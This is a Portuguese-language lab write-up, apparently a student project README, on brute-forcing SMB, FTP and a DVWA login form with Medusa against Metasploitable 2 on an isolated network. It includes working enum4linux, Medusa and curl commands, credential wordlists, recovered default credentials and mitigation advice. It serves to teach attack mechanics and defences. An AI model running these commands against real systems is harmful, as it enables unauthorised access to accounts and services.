# Laboratório de Ataques de Força Bruta com Medusa e Kali Linux

Projeto prático desenvolvido para o desafio de código da **DIO**, com o objetivo de simular ataques de força bruta em ambiente controlado, utilizando o Kali Linux e a ferramenta Medusa contra a máquina intencionalmente vulnerável **Metasploitable 2**.

## 🎯 Objetivo

Compreender na prática como ataques de força bruta funcionam contra diferentes serviços (SMB, FTP e formulário web), utilizando o Medusa como ferramenta de automação, e documentar o processo técnico completo, incluindo os problemas encontrados pelo caminho e como foram diagnosticados.

## 🧪 Ambiente de Testes

- **Atacante:** Kali Linux
- **Alvo:** Metasploitable 2 (`192.168.56.102`)
- **Rede:** Host-only no VirtualBox, isolando o laboratório da rede externa
- **Observação:** todos os testes foram realizados em ambiente isolado e controlado, exclusivamente para fins educacionais.

## 🛠️ Ferramentas Utilizadas

- Medusa v2.3
- enum4linux
- curl (para diagnóstico manual de requisições)
- Nmap (varredura inicial de portas e serviços)

---

## 📂 Wordlists Utilizadas

**`user.txt`**
```
user
msfadmin
admin
root
```

**`pass.txt`**
```
123456
mpassword
qwerty
msfadmin
```

> As wordlists foram criadas manualmente, de forma pequena e proposital, para fins didáticos. `msfadmin` foi incluída por ser a credencial padrão conhecida do Metasploitable 2.

---

## 🔎 Cenário 1 — Enumeração e Força Bruta em SMB

### Enumeração de usuários (enum4linux)

Antes do ataque, foi realizada uma enumeração via sessão SMB nula (sem autenticação), explorando uma falha de configuração comum em ambientes legados:

```
enum4linux -a 192.168.56.102 | tee enum4_output.txt
```

**Achado crítico:** o servidor permitiu sessão com usuário e senha vazios:

```
[+] Server 192.168.56.102 allows sessions using username '', password ''
```

Isso permitiu listar diversas contas locais do sistema, incluindo `msfadmin`, `root`, `postgres`, `mysql`, `ftp`, `sys`, entre outras — informação valiosa para montar uma wordlist de usuários realista para o ataque seguinte.

### Ataque de força bruta (Medusa — módulo smbnt)

```
medusa -h 192.168.56.102 -U user.txt -P pass.txt -M smbnt -v 6
```

**Resultado:**

```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

Credencial padrão `msfadmin:msfadmin` validada com sucesso, com acesso administrativo ao compartilhamento `ADMIN$`.

---

## 🔎 Cenário 2 — Força Bruta em FTP

```
medusa -h 192.168.56.102 -U user.txt -P pass.txt -M ftp
```

**Resultado:**

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
```

A mesma credencial `msfadmin:msfadmin` também foi validada no serviço FTP (ProFTPD), confirmando reuso de senha entre serviços diferentes na mesma máquina.

---

## 🔎 Cenário 3 — Tentativa de Automação em Formulário Web (DVWA)

### Comando utilizado

```
medusa -h 192.168.56.102 -U user.txt -P pass.txt -M web-form -m FORM:"/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed"
```

### Problema encontrado

Todas as tentativas retornaram erro, mesmo com o caminho da página confirmado como correto:

```
ERROR: The answer was NOT successfully received, understood, and accepted while trying user 123456: error code 404
```

### Diagnóstico

Para isolar se o problema era do comando ou do ambiente, o comportamento do servidor foi testado manualmente com `curl`:

```
curl -i -d "username=admin&password=password&Login=Login" http://192.168.56.102/dvwa/login.php
```

O servidor respondeu com **HTTP 302 Found** (redirecionamento), seguindo o padrão **Post/Redirect/Get**, e nunca com HTTP 200 na rota de login.

### Conclusão técnica

O módulo `web-form` do Medusa (nessa versão) espera uma resposta HTTP 200 para então comparar o texto de sucesso/falha no corpo da página. Como o DVWA sempre responde com 302, o módulo aborta a tentativa com erro — uma **limitação estrutural da ferramenta diante desse padrão de autenticação**, e não um erro de configuração do comando, do caminho ou das credenciais.

> Essa foi a parte mais valiosa do laboratório: em vez de assumir que o comando estava errado, a investigação com `curl` permitiu isolar a ferramenta do ambiente e confirmar a causa raiz real do problema.

---

## 🛡️ Recomendações de Mitigação

- **Eliminar credenciais padrão:** trocar imediatamente usuários e senhas padrão (`msfadmin:msfadmin`) por credenciais fortes e únicas.
- **Não reutilizar senhas entre serviços:** a mesma senha válida em SMB e FTP amplia o impacto de qualquer vazamento.
- **Desabilitar sessões SMB nulas (null session):** impedir enumeração de usuários sem autenticação.
- **Implementar bloqueio de conta (account lockout):** limitar tentativas de login após um número definido de falhas.
- **Monitorar e alertar tentativas repetidas de autenticação**, via SIEM ou logs de segurança.
- **Utilizar autenticação multifator (MFA)** sempre que possível, especialmente em serviços administrativos.
- **Para aplicações web:** implementar CAPTCHA, limitação de taxa (rate limiting) e tokens CSRF, reduzindo a eficácia de automação de login.

---

## 📚 Aprendizados

- Diferença prática entre força bruta direcionada (um usuário, várias senhas) e password spraying (vários usuários, poucas senhas).
- Importância da sintaxe correta do Medusa: `-h` para host único e `-H` para arquivo de lista de hosts.
- Como a enumeração via SMB nulo pode alimentar diretamente uma wordlist de usuários mais realista.
- Como diagnosticar falhas de ferramentas automatizadas usando `curl` para isolar o comportamento real do servidor.
- Limitações práticas de ferramentas de pentest: nem todo erro de execução é erro de configuração — às vezes é uma limitação conhecida da própria ferramenta.

## ⚠️ Aviso

Este projeto foi realizado exclusivamente em ambiente de laboratório isolado (rede host-only), com máquinas intencionalmente vulneráveis, para fins educacionais. Não deve ser reproduzido contra sistemas sem autorização explícita.

## 📎 Referências

- [Medusa — Documentação oficial](http://www.foofus.net/jmk/medusa/medusa.html)
- [DVWA — Damn Vulnerable Web Application](http://www.dvwa.co.uk/)
- [Kali Linux — Site Oficial](https://www.kali.org/)
- [Nmap — Manual Oficial](https://nmap.org/book/)
